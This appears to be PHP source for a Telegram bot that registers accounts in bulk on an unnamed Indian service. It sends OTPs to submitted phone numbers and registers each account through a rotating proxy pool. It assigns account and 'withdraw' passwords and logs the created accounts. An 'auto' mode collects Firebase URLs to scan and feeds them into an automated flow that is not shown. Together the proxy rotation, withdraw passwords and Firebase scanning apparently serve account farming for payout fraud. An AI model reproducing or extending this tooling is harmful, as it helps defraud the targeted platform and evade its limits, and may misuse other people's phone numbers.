function handleChangeWdPassInput($uid, $chat_id, $text) {
    $wdPass = trim((string)$text);
    if (!isValidWithdrawPassword($wdPass)) {
        send_premium($chat_id, [
            ['❌', null], [" WRONG PASS\n\n", null],
            ["WITHDRAW PASSWORD ME @ LAGAKAR BHEJEIN (EXAMPLE: ", null], ['Qwert@1234', null, 'code'], ["):", null],
        ], cancelKeyboard());
        return;
    }
    $state = getState($uid);
    $accPass = !isAdmin($uid)
        ? DEFAULT_USER_PASSWORD
        : (trim((string)($state['new_acc_pass'] ?? '')) ?: getUserPasswords($uid)['account_password']);
    $saved = saveUserPasswords($uid, $accPass, $wdPass);
    clearState($uid);

    if (isAdmin($uid)) {
        send_premium($chat_id, [
            ['✅', null], [" PASSWORD CONFIRMED & SAVED!\n\n", null],
            ['🔑', null], [" ACCOUNT PASS: ", null], [$saved['account_password'], null, 'code'], ["\n", null],
            ['🛡️', null], [" WITHDRAW PASS: ", null], [$saved['withdraw_password'], null, 'code'],
        ], mainMenuKeyboard($uid));
    } else {
        send_premium($chat_id, [
            ['✅', null], [" WITHDRAW PASSWORD SAVED!\n\n", null],
            ['🛡️', null], [" WITHDRAW PASS: ", null], [$saved['withdraw_password'], null, 'code'],
        ], mainMenuKeyboard($uid));
    }
}

function handleCreateStart($uid, $chat_id) {
    $passes = getUserPasswords($uid);
    if ($passes['account_password'] === '') {
        send_premium($chat_id, [['❌', null], [' PEHLE CHANGE PASSWORD YA AUTO MODE SE ACCOUNT PASSWORD SET KAREIN.', null]], mainMenuKeyboard($uid));
        return;
    }
    setState($uid, ['step'=>'awaiting_phone']);
    $parts = [
        ['🚀', null], [" CREATE ACCOUNT\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['📱', null], [" SEND YOUR 10-DIGIT PHONE NUMBER:\n\n", null],
        ['⭐', null], [" EXAMPLE: ", null], ['9876543210', null, 'code'],
    ];
    if (isAdmin($uid)) {
        $parts[] = ["\n\n🔑 ACCOUNT PASS: ", null];
        $parts[] = [$passes['account_password'], null, 'code'];
    }
    send_premium($chat_id, $parts, cancelKeyboard());
}

function handlePhoneInput($uid, $chat_id, $phone) {
    $phone = preg_replace('/\D/', '', $phone);
    if (!preg_match('/^[6-9]\d{9}$/', $phone)) {
        send_premium($chat_id, [['❌', null], [' INVALID NUMBER. SEND 10 DIGIT:', null]], cancelKeyboard());
        return;
    }
    if (isPhoneRegistered($uid, $phone)) {
        send_premium($chat_id, [
            ['⚠️', null], [" ALREADY REGISTERED\n\n", null],
            [" THIS NUMBER IS ALREADY IN YOUR ACCOUNTS FILE.", null]
        ], mainMenuKeyboard($uid));
        clearState($uid);
        return;
    }

    send_premium($chat_id, [['⏳', null], [" SENDING OTP...", null]]);

    $px = getNextProxyFromPool();
    $ch = buildSendOtpHandle($phone, $px, 'registration');
    $r = curl_exec($ch); $code = curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    $j = json_decode($r, true);

    if ($code != 200 || empty($j['success'])) {
        send_premium($chat_id, [['❌', null], [' OTP SEND FAILED. TRY AGAIN.', null]], mainMenuKeyboard($uid));
        clearState($uid);
        return;
    }
    setState($uid, ['step'=>'awaiting_otp', 'phone'=>$phone, 'proxy'=>$px]);
    send_premium($chat_id, [
        ['✅', null], [" OTP SENT TO ", null], ['+91' . $phone, null, 'code'],
        ["\n\n⭐ ", null], [" ENTER OTP FROM SMS:\n", null],
        [' FORMAT: "Your OTP is XXXX"', null],
    ], cancelKeyboard());
}

function handleOtpInput($uid, $chat_id, $otp) {
    $state = getState($uid);
    if (!$state || empty($state['phone'])) {
        send_premium($chat_id, [['SESSION EXPIRED.', null]], mainMenuKeyboard($uid)); return;
    }
    $otp = preg_replace('/\D/', '', $otp);
    if (!preg_match('/^\d{4,6}$/', $otp)) {
        send_premium($chat_id, [['❌', null], [' INVALID OTP. SEND 4-6 DIGITS.', null]], cancelKeyboard());
        return;
    }
    $phone = $state['phone'];
    $px = $state['proxy'] ?? getNextProxyFromPool();
    $pxLabel = formatProxyLabelForLog($px);
    $passes = getUserPasswords($uid);
    $activePass = !isAdmin($uid) ? DEFAULT_USER_PASSWORD : $passes['account_password'];
    if ($activePass === '') {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' ACCOUNT PASSWORD SET NAHI HAI.', null]], mainMenuKeyboard($uid));
        return;
    }
    send_premium($chat_id, [['🔄', null], [" REGISTERING...", null]]);

    $ch = buildRegisterHandle($phone, $otp, $activePass, $px);
    $r = curl_exec($ch); $code = curl_getinfo($ch, CURLINFO_HTTP_CODE); curl_close($ch);
    $j = json_decode($r, true);
    $userId = $j['data']['userid'] ?? null;

    clearState($uid);

    if (!empty($userId)) {
        saveAccount($uid, $phone, $userId);
        logAccount($phone, $userId, $uid, $activePass, $pxLabel);
        $ac = getAccountCount($uid);
        $wdDisp = $passes['withdraw_password'] !== '' ? $passes['withdraw_password'] : 'N/A';

        $parts = [
            ['✅', null], [" ACCOUNT CREATED!\n\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['📱', null], [" PHONE: ", null], [$phone, null, 'code'], ["\n", null],
        ];
        if (isAdmin($uid)) {
            $parts[] = ['🔑', null];
            $parts[] = [" PASSWORD: ", null];
            $parts[] = [$activePass, null, 'code'];
            $parts[] = ["\n", null];
        }
        $parts[] = ['🛡️', null];
        $parts[] = [" WITHDRAW PASS: ", null];
        $parts[] = [$wdDisp, null, 'code'];
        $parts[] = ["\n", null];
        $parts[] = ['🆔', null];
        $parts[] = [" USER ID: ", null];
        $parts[] = [$userId, null, 'code'];
        $parts[] = ["\n", null];
        $parts[] = ["━━━━━━━━━━━━━━━━━━\n\n", null];
        $parts[] = ['💼', null];
        $parts[] = [" TOTAL ACCOUNTS: $ac\n\n", null];
        $parts[] = ['👇', null];
        $parts[] = [" USE 'MY ACCOUNTS' TO DOWNLOAD THE FILE (CONTAINS ONLY PHONE NUMBERS)", null];

        send_premium($chat_id, $parts, mainMenuKeyboard($uid));
    } else {
        send_premium($chat_id, [
            ['❌', null], [" REGISTRATION FAILED\n\n", null],
            [' WRONG OTP OR EXPIRED. TRY /create AGAIN.', null]
        ], mainMenuKeyboard($uid));
    }
}

function handleAutoStart($uid, $chat_id) {
    $passes = getUserPasswords($uid);

    if (!isAdmin($uid)) {
        saveUserPasswords($uid, DEFAULT_USER_PASSWORD, null);
        if (isValidWithdrawPassword($passes['withdraw_password'])) {
            setState($uid, [
                'step' => 'awaiting_fb_url',
                'auto_password' => DEFAULT_USER_PASSWORD,
                'withdraw_password' => $passes['withdraw_password'],
            ]);
            send_premium($chat_id, [
                ['🔗', null], [" SEND FIREBASE\n\n", null],
                ["APNI FIREBASE URL PASTE KAREIN YA .TXT FILE BHEJEIN:", null],
            ], cancelKeyboard());
            return;
        }
        setState($uid, ['step' => 'awaiting_auto_wd_pass', 'auto_password' => DEFAULT_USER_PASSWORD]);
        send_premium($chat_id, [
            ['🛡️', null], [" ENTER WITHDRAW PASSWORD\n\n", null],
            ["WITHDRAW PASSWORD ME @ LAGAKAR BHEJEIN (EXAMPLE: ", null], ['Qwert@1234', null, 'code'], ["):", null],
        ], cancelKeyboard());
        return;
    }

    if ($passes['account_password'] !== '' && isValidWithdrawPassword($passes['withdraw_password'])) {
        setState($uid, [
            'step' => 'awaiting_fb_url',
            'auto_password' => $passes['account_password'],
            'withdraw_password' => $passes['withdraw_password'],
        ]);
        send_premium($chat_id, [
            ['🔗', null], [" SEND FIREBASE\n\n", null],
            ["APNI FIREBASE URL PASTE KAREIN YA .TXT FILE BHEJEIN:", null],
        ], cancelKeyboard());
        return;
    }

    setState($uid, ['step' => 'awaiting_auto_acc_pass']);
    send_premium($chat_id, [
        ['🔑', null], [" ENTER ACCOUNT PASSWORD\n\n", null],
        ["ACCOUNT PASSWORD BHEJEIN (EXAMPLE: ", null], ['Qwer1234', null, 'code'], ["):", null],
    ], cancelKeyboard());
}

function handleAutoAccPasswordInput($uid, $chat_id, $text) {
    $pass = trim((string)$text);
    if ($pass === '') {
        send_premium($chat_id, [['❌', null], [' WRONG PASS. ENTER ACCOUNT PASSWORD (EXAMPLE: ', null], ['Qwer1234', null, 'code'], ['):', null]], cancelKeyboard());
        return;
    }
    setState($uid, ['step' => 'awaiting_auto_wd_pass', 'auto_password' => $pass]);
    send_premium($chat_id, [
        ['✅', null], [" ACCOUNT PASSWORD SAVED: ", null], [$pass, null, 'code'],
        ["\n\n🛡️ ", null], ["ENTER WITHDRAW PASSWORD\n\n", null],
        ["WITHDRAW PASSWORD BHEJEIN (EXAMPLE: ", null], ['Qwert@1234', null, 'code'], ["):", null],
    ], cancelKeyboard());
}

function handleAutoWdPasswordInput($uid, $chat_id, $text) {
    $wdPass = trim((string)$text);
    if (!isValidWithdrawPassword($wdPass)) {
        send_premium($chat_id, [
            ['❌', null], [" WRONG PASS\n\n", null],
            ["WITHDRAW PASSWORD ME @ LAGAKAR BHEJEIN (EXAMPLE: ", null], ['Qwert@1234', null, 'code'], ["):", null],
        ], cancelKeyboard());
        return;
    }
    $st = getState($uid);
    $accPass = !isAdmin($uid)
        ? DEFAULT_USER_PASSWORD
        : (trim((string)($st['auto_password'] ?? '')) ?: getUserPasswords($uid)['account_password']);
    saveUserPasswords($uid, $accPass, $wdPass);
    setState($uid, [
        'step' => 'awaiting_fb_url',
        'auto_password' => $accPass,
        'withdraw_password' => $wdPass,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" PASSWORD CONFIRMED!\n\n", null],
        ['🔗', null], ["SEND FIREBASE\n\n", null],
        ["APNI FIREBASE URL PASTE KAREIN YA .TXT FILE BHEJEIN:", null],
    ], cancelKeyboard());
}

function startAutoScanWithUrls($uid, $chat_id, $valid_urls, $runPassword = null, $withdrawPass = '') {
    $st = getState($uid);
    $saved = getUserPasswords($uid);
    if (!isAdmin($uid)) {
        $runPassword = DEFAULT_USER_PASSWORD;
    } elseif ($runPassword === null) {
        $runPassword = !empty($st['auto_password']) ? $st['auto_password'] : $saved['account_password'];
    }
    if ($withdrawPass === '') {
        $withdrawPass = !empty($st['withdraw_password']) ? $st['withdraw_password'] : $saved['withdraw_password'];
    }
    clearState($uid);
    $scan = send_premium($chat_id, [
        ['🔍', null], [" FAST SCANNING " . count($valid_urls) . " FIREBASE...\n\n", null],
        ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
    ]);
    $scan_msg_id = $scan['result']['message_id'] ?? null;
    runAutoFlow($uid, $chat_id, $valid_urls, $scan_msg_id, $runPassword, $withdrawPass);
}

function handleFbUrlInput($uid, $chat_id, $text) {
    $valid_urls = extractFirebaseUrlsFromText($text);
    if (empty($valid_urls)) {
        send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
        return;
    }
    startAutoScanWithUrls($uid, $chat_id, $valid_urls);
}

function handleFbFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING FILE & EXTRACTING FIREBASE URLs...", null]]);
    $valid_urls = extractFirebaseUrlsFromFile($fileId);
    if ($valid_urls === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($valid_urls)) {
        send_premium($chat_id, [['❌', null], [' NO VALID FIREBASE URLs FOUND IN FILE.', null]], cancelKeyboard());
        return;
    }
    startAutoScanWithUrls($uid, $chat_id, $valid_urls);
}
